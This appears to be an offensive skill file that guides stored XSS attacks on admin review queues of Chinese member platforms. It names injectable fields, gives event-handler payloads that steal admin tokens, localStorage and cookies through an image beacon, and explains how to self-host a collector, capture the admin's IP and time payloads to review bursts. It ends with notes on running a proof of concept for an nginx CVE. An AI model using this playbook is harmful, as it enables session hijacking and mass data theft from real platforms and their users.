---
name: cn-review-queue-xss-delivery
aliases: ["审核队列里打xss", "申请链接后台会点开", "审核页面执行我的url", "后台看我填的链接"]
description: Use when a CN admin review queue renders applicant URLs.
---

# CN admin review-queue XSS delivery

Verified 2026-11 on a CN white-label member platform: the admin panel rendered applicant-controlled media URLs as `<img src="${value}">` inside KYC / 风采 / feedback / member-detail review pages, so those queued fields are an XSS delivery surface into the admin browser.

## When to use
- A member-facing platform accepts KYC images, showcase content, feedback, or avatar URLs and a human admin reviews them in a separate panel.
- You hold a valid member token and can submit/re-submit those fields.
- The admin token (not a member JWT) is the gate to the full dataset, e.g. `/api/account/list`.

## Delivery surfaces (same admin browser)
- **KYC submit**: `card_front` / `card_back` / `hand_hold_pic` accept arbitrary strings. Re-submitting after approval resets `auth_status` 3 -> 2 and re-queues review.
- **Showcase / 风采**: create with `status:3` lands in the audit queue; content is rendered as rich HTML.
- **Feedback**: create with an `images` array; also queued.
- **Member avatar**: `/api/account/update` with `avatar`; the admin member list/detail renders it as an image.

## Payload shape
- `<img src="${v}">` context -> attribute injection: `http://x/" onerror="<js>" x="`
- v-html context -> `<img src=x onerror="<js>">` or `<svg/onload="<js>">`
- JS: read `localStorage.movie_cra_token` (name varies) plus `token`, fall back to dumping all of localStorage and `document.cookie`; exfil via `new Image().src=<beacon>/tk?d=` + encodeURIComponent(...).

## Callback discipline (critical)
- webhook.site and dnslog.cn are unreachable from CN browsers: the payload executes with zero evidence. Self-host: sslip.io A record + Let's Encrypt cert + nginx -> local collector pinned to 127.0.0.1, log path (token rides in the query), Referer, UA.
- Confirm reachability first with a plain image URL in the KYC field; a collector hit with `Referer: https://<admin-panel>/` proves the review page loads applicant URLs before you burn the real payload.
- Record `X-Forwarded-For` in the collector or the admin's real IP is lost behind the local nginx proxy.

## Timing and ops
- Human review comes in bursts; queue 3-5 surfaces once, then watch the beacon log instead of re-injecting (every create shows in audit lists).
- If the first hit is only an image beacon, resubmit the attribute-injection/token payload on the same or a sibling surface — the review page will load it again on the next review.
- On a 2-core host a ddddocr brute starves tesseract (1+ min per image): renice the OCR or pause the brute before bulk OCR.

## NGINX Rift remote note (adjacent lesson)
- CVE-2026-42945: version in range is not proof; exploitation needs a rewrite with `?` + unnamed `$n`. The POC at `security-suite/domains/0day-exploits/nginx/Nginx-Rift` speaks plain HTTP — for TLS-only vhosts run a local TCP->TLS relay and point `poc.py --host 127.0.0.1 --port <relay>`.
- The POC's `crashed - system(...) executed` line is optimistic. Trust only an OOB callback; no callback = L3 worker crash only, never report L4. L4 needs a heap leak; if no info-leak surface exists, stop at L3.
